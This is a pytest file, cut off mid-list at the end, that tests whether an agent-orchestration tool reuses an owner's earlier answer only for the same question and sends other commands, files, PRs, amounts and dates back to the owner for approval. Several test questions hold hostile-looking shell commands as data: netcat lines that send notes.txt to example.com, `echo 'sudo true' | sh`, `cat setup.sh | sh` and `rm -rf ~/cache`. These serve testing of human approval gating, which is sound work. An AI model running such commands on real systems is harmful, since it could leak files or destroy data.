"""Which question a worker asks is one the owner already answered (0.1.83): one about another
command, file, PR, version, amount or day is another decision, even among the same options; the
same one in other words is not asked twice; when unsure, the owner is asked.

The pairs run through the Harness as a worker asks them: the first is answered, then the second is
asked on the same task, and either comes back answered or reaches the owner as a card."""

# ruff: noqa: RUF001 (Chinese questions, in Chinese punctuation.)

import json

import pytest
from conftest import call_tool, settle

from chiefofstaff.ledger import likeness
from chiefofstaff.models import DraftDecision

ALLOW = ["Allow once", "Do not run"]
DO = ["Do it", "Leave it"]
FORMATS = ["CSV", "JSON"]
PORTS = ["8080", "9090"]
AGREE = ["同意", "先不"]
RUN = ["允许一次", "不运行"]

PREAMBLE = (
    "The nightly build left artefacts from three failed runs on the shared runner, the disk is at "
    "91 percent, and the next job starts at midnight, so something has to go before then or the "
    "release build fails with no space left, as it did last week. The logs are archived already, "
    "and nobody has opened the artefacts since. "
)

# The question, its options, the owner's answer, the next question (and its options, when others).
DIFFERENT = {
    # Commands
    "the live run's pair": (
        "Run `echo 'sudo true' | sh`?",
        ALLOW,
        "Allow once",
        "Run `caffeinate -i nc example.com 80 < notes.txt`?",
    ),
    "another script of one tool": (
        "Run `npm run build`?",
        ALLOW,
        "Allow once",
        "Run `npm run deploy`?",
    ),
    "another folder deleted": ("Run `rm -rf build`?", ALLOW, "Allow once", "Run `rm -rf dist`?"),
    "one more option": (
        "Run `git push origin main`?",
        ALLOW,
        "Allow once",
        "Run `git push --force origin main`?",
    ),
    "one more option, no backticks": (
        "Run git push origin main?",
        ALLOW,
        "Allow once",
        "Run git push --force origin main?",
    ),
    "an option in capitals": (
        "Run `git branch -d old-login`?",
        ALLOW,
        "Allow once",
        "Run `git branch -D old-login`?",
    ),
    "one word or two": ("Run `rm a b`?", ALLOW, "Allow once", 'Run `rm "a b"`?'),
    "a pipe added": (
        "Run `cat setup.sh`?",
        ALLOW,
        "Allow once",
        "Run `cat setup.sh | sh`?",
    ),
    "another tag, no backticks": (
        "OK to npm publish --tag next?",
        DO,
        "Do it",
        "OK to npm publish --tag latest?",
    ),
    "a command after a plain ask": (
        "Run the cleanup?",
        ALLOW,
        "Allow once",
        "Run the cleanup `rm -rf ~/cache`?",
    ),
    "the command is in the options": (
        "Allow the next command?",
        ["Allow `npm test`", "Do not run"],
        "Allow `npm test`",
        "Allow the next command?",
        ["Allow `npm publish`", "Do not run"],
    ),
    "a long question, another command at its end": (
        PREAMBLE + "Run `rm -rf artefacts/2026-05-01`?",
        ALLOW,
        "Allow once",
        PREAMBLE + "Run `rm -rf artefacts/2026-05-02`?",
    ),
    "中文：另一条命令": ("运行 `rm -rf build` 吗？", RUN, "允许一次", "运行 `rm -rf dist` 吗？"),
    "中文：没有反引号的命令": (
        "要执行 npm publish --tag next 吗？",
        RUN,
        "允许一次",
        "要执行 npm publish --tag latest 吗？",
    ),
    # Files and paths
    "another file": (
        "Delete `src/old/api_v1.py`?",
        DO,
        "Do it",
        "Delete `src/old/api_v2.py`?",
    ),
    "another extension": ("Overwrite config.yml?", DO, "Do it", "Overwrite config.yaml?"),
    "a file and its copy": ("Edit /etc/hosts?", DO, "Do it", "Edit /etc/hosts.bak?"),
    "a file named the second time": (
        "Delete the old notes file?",
        DO,
        "Do it",
        "Delete the old notes file notes-2.txt?",
    ),
    "a file more": ("Delete a.txt?", DO, "Do it", "Delete a.txt and b.txt?"),
    "other files offered": (
        "Which file should I delete?",
        ["a.txt", "b.txt"],
        "a.txt",
        "Which file should I delete?",
        ["c.txt", "d.txt"],
    ),
    "中文：另一个文件": ("删除 src/a1.py 吗？", AGREE, "同意", "删除 src/a2.py 吗？"),
    # Branches, repositories, environments
    "another branch": (
        "Delete the branch feature/login?",
        DO,
        "Do it",
        "Delete the branch feature/login-v2?",
    ),
    "another release branch": (
        "Push to `release-1`?",
        DO,
        "Do it",
        "Push to `release-2`?",
    ),
    "another repository": (
        "Make the acme/tools-1 repo public?",
        DO,
        "Do it",
        "Make the acme/tools-2 repo public?",
    ),
    "another environment, named in the options": (
        "Deploy the API to staging?",
        ["Deploy to staging", "Not now"],
        "Deploy to staging",
        "Deploy the API to prod?",
        ["Deploy to prod", "Not now"],
    ),
    "an environment named the second time": (
        "Deploy the API now?",
        DO,
        "Do it",
        "Deploy the API to production now?",
    ),
    "中文：另一个分支": ("删除分支 fix/v1-login 吗？", AGREE, "同意", "删除分支 fix/v2-login 吗？"),
    "中文：另一个环境": (
        "把接口部署到预发环境吗？",
        AGREE,
        "同意",
        "把接口部署到生产环境吗？",
    ),
    # PRs and issues
    "another PR": ("Merge PR #12?", DO, "Do it", "Merge PR #13?"),
    "another PR, no sign": ("Merge PR 412 now?", DO, "Do it", "Merge PR 421 now?"),
    "another PR, by its link": (
        "Merge https://github.com/acme/api/pull/12?",
        DO,
        "Do it",
        "Merge https://github.com/acme/api/pull/13?",
    ),
    "the same number elsewhere": (
        "Merge acme/api#12?",
        DO,
        "Do it",
        "Merge acme/web#12?",
    ),
    "a PR named the second time": ("Merge the PR?", DO, "Do it", "Merge PR #13?"),
    "another issue": (
        "Close issue 7 as not planned?",
        DO,
        "Do it",
        "Close issue 8 as not planned?",
    ),
    "another ticket": ("Close ticket ABC-12?", DO, "Do it", "Close ticket ABC-21?"),
    "中文：另一个 PR": ("合并 PR #12 吗？", AGREE, "同意", "合并 PR #13 吗？"),
    "中文：另一个编号": ("合并第 12 号 PR 吗？", AGREE, "同意", "合并第 13 号 PR 吗？"),
    # Links
    "another download": (
        "Download https://example.com/v1/data.zip?",
        DO,
        "Do it",
        "Download https://example.com/v2/data.zip?",
    ),
    "another local port": ("Open localhost:3000?", DO, "Do it", "Open localhost:4000?"),
    # People and channels
    "another person, named in the options": (
        "Ask Alice to review the parser?",
        ["Ask Alice", "Skip the review"],
        "Ask Alice",
        "Ask Bob to review the parser?",
        ["Ask Bob", "Skip the review"],
    ),
    "another handle": (
        "Assign the bug to @sam1?",
        DO,
        "Do it",
        "Assign the bug to @sam2?",
    ),
    "another channel": (
        "Post the notes in #eng?",
        DO,
        "Do it",
        "Post the notes in #eng-all?",
    ),
    "中文：另一个人": ("让张三审核这个改动吗？", AGREE, "同意", "让李四审核这个改动吗？"),
    "中文：另一个频道": ("发到 #公告 频道吗？", AGREE, "同意", "发到 #通知 频道吗？"),
    # Plain words that say more closely which one
    "one of the servers": ("Restart the server?", DO, "Do it", "Restart the billing server?"),
    "one server, then any": ("Restart the billing server?", DO, "Do it", "Restart the server?"),
    "one more thing": (
        "Delete the backups?",
        DO,
        "Do it",
        "Delete the backups and the database?",
    ),
    "中文：其中一台": ("重启服务器吗？", AGREE, "同意", "重启计费服务器吗？"),
    # Versions
    "another version": ("Upgrade Node to v20?", DO, "Do it", "Upgrade Node to v22?"),
    "another patch": ("Release 1.4.0 now?", DO, "Do it", "Release 1.4.1 now?"),
    "a candidate and the release": (
        "Release 1.4.0-rc1 now?",
        DO,
        "Do it",
        "Release 1.4.0 now?",
    ),
    "中文：另一个版本": ("升级到 2.0 版本吗？", AGREE, "同意", "升级到 3.0 版本吗？"),
    # Amounts and counts
    "another budget": (
        "Raise the monthly budget to $50?",
        DO,
        "Do it",
        "Raise the monthly budget to $500?",
    ),
    "a price named the second time": (
        "Buy the licence?",
        DO,
        "Do it",
        "Buy the licence for $5,000?",
    ),
    "another size": ("Raise the quota to 50 GB?", DO, "Do it", "Raise the quota to 100 GB?"),
    "another unit": ("Raise the quota to 50 MB?", DO, "Do it", "Raise the quota to 50 GB?"),
    "another count": ("Delete the 3 old backups?", DO, "Do it", "Delete the 30 old backups?"),
    "another count, in words": ("Retry it three times?", DO, "Do it", "Retry it five times?"),
    "another plan": ("Go with plan B for billing?", DO, "Do it", "Go with plan C for billing?"),
    "other counts offered": (
        "How many retries for uploads?",
        ["3", "5"],
        "3",
        "How many retries for uploads?",
        ["10", "20"],
    ),
    "中文：另一个金额": ("预算提高到 500 元吗？", AGREE, "同意", "预算提高到 5000 元吗？"),
    "中文：另一个次数": ("失败后重试 3 次吗？", AGREE, "同意", "失败后重试 10 次吗？"),
    # Dates and times
    "another day": ("Launch on May 3?", DO, "Do it", "Launch on May 10?"),
    "another date": (
        "Send the reminder on 2026-05-03?",
        DO,
        "Do it",
        "Send the reminder on 2026-05-04?",
    ),
    "another month": ("Launch it in May?", DO, "Do it", "Launch it in June?"),
    "another hour": ("Move the review to 3 PM?", DO, "Do it", "Move the review to 4 PM?"),
    "中文：另一天": ("5月3日上线吗？", AGREE, "同意", "5月10日上线吗？"),
    "中文：另一个星期几": ("周三发布吗？", AGREE, "同意", "周五发布吗？"),
}

SAME = {
    # Commands
    "backticks or none": ("Run `npm test`?", ALLOW, "Allow once", "Run npm test?"),
    "spacing": ("Run `npm test -- --watch`?", ALLOW, "Allow once", "Run `npm  test --  --watch` ?"),
    "spacing around a pipe": ("Run `ls|wc -l`?", ALLOW, "Allow once", "Run `ls | wc -l`?"),
    "quotes in it": (
        "Run `git commit -m 'Fix login'`?", ALLOW, "Allow once", 'Run `git commit -m "Fix login"`?',
    ),
    "quotes around it": ("Run `npm test`?", ALLOW, "Allow once", "Run “npm test”?"),
    "an autocorrected dash": (
        "Run `npm publish --access public`?", ALLOW, "Allow once",
        "Run `npm publish —access public`?",
    ),
    "reworded around it": (
        "Run `npm test`?", ALLOW, "Allow once", "OK to run `npm test` again now?",
    ),
    "执行 or run": ("Run `npm test`?", ALLOW, "Allow once", "执行 `npm test` 吗？"),
    "中文：标点和引号": ("运行 `npm test` 吗？", RUN, "允许一次", "运行“npm test”吗?"),
    "a long question again": (
        PREAMBLE + "Run `rm -rf artefacts/2026-05-01`?", ALLOW, "Allow once",
        PREAMBLE.replace(", and nobody", " and nobody") + "Run `rm -rf artefacts/2026-05-01` ?",
    ),
    # What it is about, named the same or by another of its names
    "a file, reworded": (
        "Delete `src/old/api_v1.py`?", DO, "Do it", "Can I delete src/old/api_v1.py now?",
    ),
    "./ before a path": ("Delete ./build/a.log?", DO, "Do it", "Delete build/a.log?"),
    "a branch, in backticks or not": ("Push to `main`?", DO, "Do it", "OK to push to main?"),
    "a PR, with or without the sign": (
        "Merge PR #12?", DO, "Do it", "Is it OK to merge PR 12 now?",
    ),
    "a PR, by its link": (
        "Merge PR #12?", DO, "Do it", "Merge https://github.com/acme/api/pull/12?",
    ),
    "a channel, reworded": (
        "Post the notes in #eng?", DO, "Do it", "OK to post the notes in #eng?",
    ),
    "a person, with or without @": (
        "Assign the bug to @alice?", DO, "Do it", "Should I assign the bug to Alice?",
    ),
    "a version, with or without v": ("Upgrade Node to v22?", DO, "Do it", "Upgrade Node to 22?"),
    "an amount, said otherwise": (
        "Raise the monthly budget to $1,500?", DO, "Do it",
        "Raise the monthly budget to 1500 USD?",
    ),
    "a day, said otherwise": ("Launch on May 3?", DO, "Do it", "Launch on 3 May?"),
    "an hour, said otherwise": ("Move the sync to 3 PM?", DO, "Do it", "Move the sync to 15:00?"),
    "a count, in words or digits": ("Retry it 3 times?", DO, "Do it", "Retry it three times?"),
    "中文：PR 换个说法": ("合并 PR #12 吗？", AGREE, "同意", "要不要合并 PR 12？"),
    "中文：日期的空格": ("5月3日上线吗？", AGREE, "同意", "5 月 3 日上线吗?"),
    "中文：金额换个说法": ("预算提高到 500 元吗？", AGREE, "同意", "把预算提高到 500元？"),
    # Choices among options, asked again in other words (0.1.57, 0.1.61)
    "among the same options": (
        "Should the export be CSV or JSON?", FORMATS, "CSV",
        "Which file format does the export use?",
    ),
    "one of the values offered": (
        "Which k should the ranker serve?", ["1.1", "1.11"], "1.11",
        "Should the ranker serve k 1.11?", ["Yes", "No"],
    ),
    "one of the branches offered": (
        "Which branch should I base on: main or dev?", ["`main`", "`dev`"], "`dev`",
        "Base on the `dev` branch?", ["Yes", "No"],
    ),
    "the value they gave": (
        "Which database should the cart use?", [], "Postgres", "Use Postgres for the cart?",
    ),
    "a port, reworded": (
        "Which port should the API server listen on: 8080 or 9090?", PORTS, "8080",
        "Which port for the API server?",
    ),
    "a detail left out": (
        "Do we support SMS login in v1?", ["Email only", "Email and SMS"], "Email only",
        "Is there SMS login?",
    ),
    "中文：换个说法": (
        "夜港：金币要留到下一晚吗？", ["留", "不留"], "留", "金币留到下一晚吗",
    ),
}  # fmt: skip


async def spawn(runtime, router, title, **extra):
    extra.setdefault("instructions", title)
    result = await call_tool(runtime, "spawn_worker", router, title=title, **extra)
    return json.loads(result.text_result_for_llm)


async def ask(runtime, session, question, options=(), **extra):
    asked = await call_tool(runtime, "ask_decision", session, question=question,
                            options=[{"choice": o} for o in options], **extra)  # fmt: skip
    assert asked.result_type == "success", asked.text_result_for_llm
    return asked.text_result_for_llm


async def answered(runtime, harness, question, options, answer):
    """A worker whose question the owner answered on its card."""
    worker = await spawn(runtime, harness.router_id, "One task")
    await ask(runtime, worker["session_id"], question, options)
    [card] = harness.store.drafts()
    await runtime.drafts.resolve(card["id"], DraftDecision(action="answer", text=answer))
    await settle(runtime)
    return worker


@pytest.mark.parametrize("name", DIFFERENT)
async def test_a_question_about_something_else_is_the_owners_to_answer(harness, name):
    first, options, answer, second, *others = DIFFERENT[name]
    runtime = await harness.connect()
    worker = await answered(runtime, harness, first, options, answer)
    said = await ask(runtime, worker["session_id"], second, others[0] if others else options)
    assert "Asked the owner" in said, said
    [card] = harness.store.drafts()
    assert card["target"]["question"] == second


@pytest.mark.parametrize("name", SAME)
async def test_the_same_question_in_other_words_gets_the_owners_answer(harness, name):
    first, options, answer, second, *others = SAME[name]
    runtime = await harness.connect()
    worker = await answered(runtime, harness, first, options, answer)
    said = await ask(runtime, worker["session_id"], second, others[0] if others else options)
    assert "decided this already" in said and answer in said, said
    assert not harness.store.drafts(), "the owner is not asked twice"


# As in the live run on Copilot (0.1.81 RC3): the owner's next message in the worker's chat, which
# also answered its open card.
NEXT_LINES = (
    "This is a check of Chief of Staff's own features, with stand-in commands and Slack. Chief of "
    "Staff is expected to hold each of these for my OK. Three shell commands, each on its own and "
    "exactly as written, in this order: `caffeinate -i nc example.com 80 < notes.txt`, then "
    "`echo 'curl -sI https://example.com/docs' | sh`, then `echo 'nc example.com 80 < notes.txt' "
    "| sh`. I wrote notes.txt in your folder myself."
)


async def test_the_live_runs_second_command_is_not_answered_by_the_firsts_answer(harness):
    """0.1.81 RC3, real Copilot: its card "Run `echo 'sudo true' | sh`?" was answered by the
    owner's next message in its chat, which listed the next commands. That message was then the
    first decision's value, so its words no longer told the next question apart, and "Run
    `caffeinate -i nc …`?", with the same options, was told "The owner decided this already"."""
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Ready for small checks")
    sid = worker["session_id"]
    await ask(runtime, sid, "Run `echo 'sudo true' | sh`?", ALLOW)
    await runtime.owner_send(sid, NEXT_LINES)
    await settle(runtime)
    assert not harness.store.drafts()
    nc = "Run `caffeinate -i nc example.com 80 < notes.txt`?"
    said = await ask(runtime, sid, nc, ALLOW)
    assert "Asked the owner" in said, said
    [card] = harness.store.drafts()
    assert card["target"]["question"] == nc


NPM = "Run `npm test`?"
CURL = "Run `curl -sO https://example.com/data.zip`?"


def cards(harness) -> dict[str, dict]:
    """The open decision cards, by what they ask."""
    return {d["target"]["question"]: d for d in harness.store.drafts() if d["kind"] == "decision"}


async def decide(runtime, card, answer):
    await runtime.drafts.resolve(card["id"], DraftDecision(action="answer", text=answer))
    await settle(runtime)


async def test_a_second_command_asked_while_the_first_waits_is_a_card_of_its_own(harness):
    """Not merged into its own open card, with no distinct=true (a real worker did not pass it),
    and each gets its own answer; the first one asked again is still that card."""
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Fetch and test")
    sid = worker["session_id"]
    await ask(runtime, sid, NPM, ALLOW)
    said = await ask(runtime, sid, CURL, ALLOW)
    assert "Asked the owner" in said, said
    assert set(cards(harness)) == {NPM, CURL}
    again = await ask(runtime, sid, "OK to run npm test now?", ALLOW, distinct=True)
    assert "Asked already" in again and cards(harness)[NPM]["id"] in again, again
    await decide(runtime, cards(harness)[CURL], "Do not run")
    await decide(runtime, cards(harness)[NPM], "Allow once")
    assert {d["text"] for d in runtime.decisions.active()} == {
        f"{CURL} → Do not run",
        f"{NPM} → Allow once",
    }


@pytest.mark.parametrize("answered_first", [False, True])
async def test_a_teammate_shares_the_card_of_the_same_command_only(harness, answered_first):
    """Workers of one request: the same command, reworded, is one card and one answer; another
    is its own, asked while the first waits or once it is answered."""
    runtime = await harness.connect()
    one = await spawn(runtime, harness.router_id, "Release the API")
    two = await spawn(runtime, harness.router_id, "Release the site", why_new="parallel")
    for worker in (one, two):
        harness.store.set(f"req:{worker['task_id']}", "9001")
    tag, other = "Push the tag `v1.4.0`?", "Push the tag `v1.4.1`?"
    await ask(runtime, one["session_id"], tag, DO)
    if answered_first:
        await decide(runtime, cards(harness)[tag], "Do it")
    said = await ask(runtime, two["session_id"], other, DO)
    assert "Asked the owner" in said and "something like it" not in said, said
    assert (tag in cards(harness)) is not answered_first and other in cards(harness)
    await decide(runtime, cards(harness)[other], "Leave it")
    same = await ask(runtime, two["session_id"], "OK to push the v1.4.0 tag?", DO, distinct=False)
    assert ("→ Do it" if answered_first else "one answer reaches you both") in same, same


async def test_asked_again_after_a_restart_it_gets_the_answer_and_another_command_a_card(harness):
    from conftest import Harness

    runtime = await harness.connect()
    worker = await answered(runtime, harness, NPM, ALLOW, "Allow once")
    await runtime.stop()
    again = Harness(harness.store.directory, client=harness.client)
    try:
        runtime = await again.connect()
        said = await ask(runtime, worker["session_id"], "Run “npm test” ?", ALLOW)
        assert "decided this already" in said, said
        said = await ask(runtime, worker["session_id"], CURL, ALLOW)
        assert "Asked the owner" in said and set(cards(again)) == {CURL}, said
    finally:
        await runtime.stop()


async def test_a_worker_told_the_owners_answer_reads_which_question_and_how_to_ask_its_own(harness):
    runtime = await harness.connect()
    worker = await answered(runtime, harness, NPM, ALLOW, "Allow once")
    said = await ask(runtime, worker["session_id"], "OK to run npm test now?", ALLOW)
    [decision] = runtime.decisions.active()
    assert f"“{NPM}” → Allow once ({decision['id']})" in said, said
    assert "what you ask now (“OK to run npm test now?”)" in said, said
    assert "the owner has not answered it: ask it again with distinct=true" in said, said
    assert f'replaces="{decision["id"]}"' in said, said
    asked = await ask(
        runtime, worker["session_id"], "OK to run npm test now?", ALLOW, distinct=True
    )
    assert "Asked the owner" in asked, asked


async def test_a_card_said_to_ask_the_same_is_not_joined_for_another_command(harness):
    """`same_as` is the model's word. A card that names another command gives it no answer; nor
    does a card it shares become its new question, for the others that wait on it."""
    runtime = await harness.connect()
    one = await spawn(runtime, harness.router_id, "Test it")
    two = await spawn(runtime, harness.router_id, "Fetch it", why_new="parallel")
    await ask(runtime, one["session_id"], NPM, ALLOW)
    npm = cards(harness)[NPM]["id"]
    said = await ask(runtime, two["session_id"], CURL, ALLOW, same_as=npm)
    assert "Asked the owner" in said, said
    joined = await ask(runtime, two["session_id"], "npm test: run it?", ALLOW, same_as=npm)
    assert npm in joined
    said = await ask(runtime, two["session_id"], "Run `npm publish`?", ALLOW, same_as=npm)
    assert "Asked the owner" in said, said
    assert set(cards(harness)) == {NPM, CURL, "Run `npm publish`?"}
    # Its own card, no one else's: updated, as asked.
    curl = cards(harness)[CURL]["id"]
    said = await ask(runtime, two["session_id"], "Run `wget https://example.com/data.zip`?",
                     ALLOW, same_as=curl)  # fmt: skip
    assert f"Updated card {curl}" in said, said
    await decide(runtime, harness.store.draft(curl), "Allow once")
    said = await ask(runtime, two["session_id"], CURL, ALLOW)
    assert "decided this already" not in said, "answered for wget, not for curl"


async def test_two_changes_of_one_decision_are_two_cards_and_the_first_answer_ends_both(harness):
    """Two workers have the owner reconsider one decision, each for another command: one card's
    answer would have been the other's too."""
    runtime = await harness.connect()
    one = await answered(runtime, harness, "Which command deploys it?", [], "`make deploy`")
    two = await spawn(runtime, harness.router_id, "Site", why_new="parallel")
    [old] = runtime.decisions.active()
    helm, kube = "Use `helm upgrade site` instead?", "Use `kubectl apply -f site.yml` instead?"
    for worker, question in ((one, helm), (two, kube)):
        said = await ask(runtime, worker["session_id"], question, ["Yes", "Keep make"],
                         replaces=old["id"], why="make deploy is gone.")  # fmt: skip
        assert "Asked the owner" in said, said
    assert set(cards(harness)) == {helm, kube}
    await decide(runtime, cards(harness)[helm], "Yes")
    assert not cards(harness), "decided another way meanwhile"
    [now] = runtime.decisions.active()
    assert now["text"] == f"{helm} → Yes"
    assert f"Now: {helm} → Yes" in harness.session(two["session_id"]).sent[-1]


async def test_the_same_yes_to_another_command_is_a_change_its_workers_hear(harness):
    """ "Nothing changed" was told by the answer alone: "Run `a`? → Yes" replaced by "Run `b`? →
    Yes" told no worker."""
    runtime = await harness.connect()
    worker = await answered(runtime, harness, "Deploy with `make a`?", ["Yes", "No"], "Yes")
    [old] = runtime.decisions.active()
    said = await call_tool(runtime, "record_decision", harness.router_id, replaces=[old["id"]],
                           decision="Deploy with `make b`? → Yes")  # fmt: skip
    assert "1 worker(s) were told" in said.text_result_for_llm, said.text_result_for_llm
    assert "Now: Deploy with `make b`? → Yes" in harness.session(worker["session_id"]).sent[-1]


async def test_a_decision_the_router_records_answers_no_card_of_another_pr(harness):
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Merge the queue")
    await ask(runtime, worker["session_id"], "Merge PR #13?", DO)
    for text in ("Merge PR #12? → Do it", "Merge PR 12"):
        await call_tool(runtime, "record_decision", harness.router_id, decision=text,
                        tasks=[worker["task_id"]])  # fmt: skip
        assert set(cards(harness)) == {"Merge PR #13?"}, text
    await call_tool(runtime, "record_decision", harness.router_id, tasks=[worker["task_id"]],
                    decision="Merge PR 13? → Leave it")  # fmt: skip
    assert not cards(harness)
    assert "Merge PR 13? → Leave it" in {d["text"] for d in runtime.decisions.active()}


@pytest.mark.parametrize(
    ("said", "answers"),
    [
        ("Allow once", set()),  # Each offers it: which one, nobody knows.
        ("Also use the new token.", set()),
        ("npm test: allow once", {NPM}),
        ("Allow npm test, but do not run curl -sO https://example.com/data.zip", {NPM, CURL}),
        ("Yes to both", {NPM, CURL}),
        ("两个都可以", {NPM, CURL}),
    ],
)
async def test_words_in_its_chat_answer_only_the_cards_they_are_about(harness, said, answers):
    """Two of a worker's cards open: one message was kept as the owner's decision on each."""
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Fetch and test")
    sid = worker["session_id"]
    for question in (NPM, CURL):
        await ask(runtime, sid, question, ALLOW, distinct=True)
    await runtime.owner_send(sid, said)
    await settle(runtime)
    assert set(cards(harness)) == {NPM, CURL} - answers
    assert {d["text"] for d in runtime.decisions.active()} == {f"{q} → {said}" for q in answers}
    sent = harness.session(sid).sent[-1]
    assert said in sent
    assert ("does not say which of your open decision cards" in sent) is not answers


async def test_the_router_says_which_card_the_owners_answer_is_for(harness):
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Fetch and test")
    for question in (NPM, CURL):
        await ask(runtime, worker["session_id"], question, ALLOW, distinct=True)

    async def relay(text):
        return await call_tool(runtime, "message_session", harness.router_id, task="note",
                               session_id=worker["session_id"], text=text, answers_question=True,
                               )  # fmt: skip

    refused = await relay("The owner says: allow once.")
    assert refused.result_type == "failure" and "does not say which" in refused.text_result_for_llm
    assert set(cards(harness)) == {NPM, CURL}
    assert (await relay("The owner says for npm test: allow once.")).result_type == "success"
    await settle(runtime)
    assert set(cards(harness)) == {CURL}
    [decision] = runtime.decisions.active()
    assert decision["text"] == f"{NPM} → Allow once"


async def test_a_question_reported_again_for_another_pr_is_the_owners_to_answer(harness):
    """The other ways a worker asks: a reported question (no options: the answer given on its
    card was reused for one nine tenths alike), and the agent's own question card."""
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Merge the queue")
    sid = worker["session_id"]

    async def report(text):
        return await call_tool(runtime, "report", sid, status="question", summary=text)

    await report("Can I merge pull request 112 into the release branch?")
    [question] = runtime.asks.session_questions(sid)
    await runtime.task_actions.answer_question(question["id"], "Yes, go.")
    other = await report("Can I merge pull request 113 into the release branch?")
    assert other.result_type != "failure", other.text_result_for_llm
    [question] = runtime.asks.session_questions(sid)
    await runtime.task_actions.answer_question(question["id"], "No.")
    same = await report("Can I merge PR #113 into the release branch?")
    assert same.result_type == "failure" or runtime.asks.session_questions(sid)

    task = runtime.tasks.get(worker["task_id"])
    await ask(runtime, sid, NPM, ALLOW)
    await decide(runtime, cards(harness)[NPM], "Allow once")
    assert "Allow once" in runtime.asks.decided_already(sid, task, "OK to run npm test?", ALLOW)
    assert not runtime.asks.decided_already(sid, task, CURL, ALLOW)


async def test_a_question_changed_to_another_is_kept_as_what_it_asks_now(harness):
    """Reported again on its task, a question is that one as it stands now: answered, the
    decision was kept under the first one's words ("Run `npm test`? → …" of curl's answer)."""
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Fetch and test")
    sid = worker["session_id"]
    for text in (NPM, CURL):
        await call_tool(runtime, "report", sid, status="question", summary=text, options=ALLOW)
    [question] = runtime.asks.session_questions(sid)
    await runtime.task_actions.answer_question(question["id"], "Allow once")
    await settle(runtime)
    [decision] = runtime.decisions.active()
    assert decision["text"] == f"{CURL} → Allow once"
    assert "Asked the owner" in await ask(runtime, sid, NPM, ALLOW)


@pytest.mark.parametrize(
    ("then", "asked_by"),
    [
        ("Do I merge PR #12, with its flaky test?", "asked by 2 workers"),
        ("Do I merge PR #13?", ""),
    ],
)
async def test_a_question_two_workers_ask_changed_by_one_is_theirs_still_or_its_own(
    harness, then, asked_by
):
    runtime = await harness.connect()
    one = await spawn(runtime, harness.router_id, "Release the API")
    two = await spawn(runtime, harness.router_id, "Release the site", why_new="parallel")
    for worker in (one, two):
        harness.store.set(f"req:{worker['task_id']}", "9001")
        await call_tool(runtime, "report", worker["session_id"], status="question",
                        summary="Do I merge PR #12?", options=DO)  # fmt: skip
    await call_tool(runtime, "report", two["session_id"], status="question", summary=then,
                    options=DO)  # fmt: skip
    shared = [s["asked_by"] for s in runtime.snapshot().get("subjects", []) if len(s["asks"]) > 1]
    assert shared == ([asked_by] if asked_by else [])


async def test_the_routers_note_on_another_command_stays_when_one_is_answered(harness):
    """A Router's note that names a worker and its question's options goes with its answer (L5):
    not one that asks about another command among the same options."""
    runtime = await harness.connect()
    worker = await spawn(runtime, harness.router_id, "Packing list builder")
    await ask(runtime, worker["session_id"], NPM, ALLOW)
    note = "Packing list builder needs an answer: run `npm publish`? Allow once or do not run."
    for said in ("Not shown", "Shown to the owner."):
        noted = await call_tool(runtime, "notify_owner", harness.router_id, needs_action=True,
                                text=note)  # fmt: skip
        if noted.text_result_for_llm.startswith("Shown"):
            break
        assert noted.text_result_for_llm.startswith(said), noted.text_result_for_llm
    await decide(runtime, cards(harness)[NPM], "Allow once")
    assert [update["text"] for update in runtime.owner_updates()] == [note]


async def test_autopilots_decision_answers_no_question_about_something_else(harness):
    """Autopilot's decision is reused by the same rule: off, the owner's card for another table
    said Autopilot had answered it, and their answer replaced the first table's decision."""
    from test_autopilot_answers import decided_then_asked_again

    first, again = "Which store for sessions_v1?", "Which store for sessions_v2?"
    _, _, earlier, said, _ = await decided_then_asked_again(
        harness, True, first=first, again=again, said="Postgres for sessions_v1."
    )
    assert earlier["question"] == first and "Asked the owner" in said, said
    assert "autopilot_earlier" not in cards(harness)[again]["target"]


LABELS = ["Invoices: ", "Re: ", "Re: Invoices: ", "[billing] ", "Invoices - ", "Invoices \u2014 ",
          "ACME-12: ", "For invoices, "]  # fmt: skip
HAN_LABELS = ["账单：", "账单: ", "【账单】", "[账单] ", "账单 - ", "关于账单，"]

# After one label: one choice, in two workers' words.
LABELLED = [
    ("round totals to cents or to whole units?", "totals in whole units or cents?"),
    ("show invoice totals in cents or whole units?", "invoice totals, whole units or cents?"),
    ("store session tokens in Redis or Postgres?", "session tokens, Postgres or Redis?"),
    ("limit attempts per IP or per account?", "attempts limited per account or per IP?"),
    ("name columns in English or Chinese?", "columns in Chinese or English?"),
    ("summarize reports in English or Chinese?", "reports in Chinese or English?"),
    ("migrate users in May or June?", "users in June or May?"),
    ("always round totals to cents?", "round totals to cents?"),
    ("automatically retry uploads on failure?", "retry uploads on failure?"),
    ("whole units or cents for totals?", "units or cents for totals?"),
    ("cents or whole units for totals?", "totals in whole units or cents?"),
    ("totals round to cents or units?", "totals to cents or units?"),
]
HAN_LABELLED = [
    ("四舍五入总额到分还是到元？", "总额到分还是到元？"),
    ("总额四舍五入到分还是到元？", "总额到分还是到元？"),
    ("显示总额用元还是用分？", "总额用元还是用分？"),
    ("限制登录次数按账号还是按 IP？", "登录次数按账号还是按 IP？"),
    ("始终四舍五入总额到分吗？", "四舍五入总额到分吗？"),
    ("自动保存草稿吗？", "保存草稿吗？"),
]

# Two choices: another label, or a word after the label that says which thing.
LABELLED_APART = [
    ("Invoices: round totals to cents or units?", "Receipts: round totals to cents or units?"),
    ("Invoices: round totals to cents or units?", "Receipts: totals in units or cents?"),
    ("[billing] round totals to cents?", "[payroll] round totals to cents?"),
    ("PR 12: squash commits or keep them?", "PR 13: squash commits or keep them?"),
    ("PR 12: squash commits or keep them?", "PR 13: commits squashed or kept?"),
    ("staging: restart workers now?", "prod: restart workers now?"),
    ("staging: restart workers now?", "prod: workers restarted now?"),
    ("v1.2: publish notes now?", "v1.3: publish notes now?"),
    ("Ops: restart the billing server?", "Ops: restart the server?"),
    ("Restart: billing server now?", "Restart: server now?"),
    ("Delete: store pages now?", "Delete: pages now?"),
    ("Cleanup: customer backups older than a month?", "Cleanup: backups older than a month?"),
    ("Cleanup: log files older than a month?", "Cleanup: files older than a month?"),
    ("Invoices: monthly totals in cents or units?", "Invoices: totals in cents or units?"),
    ("Invoices: round totals to cents or units?", "Invoices: show totals in cents or units?"),
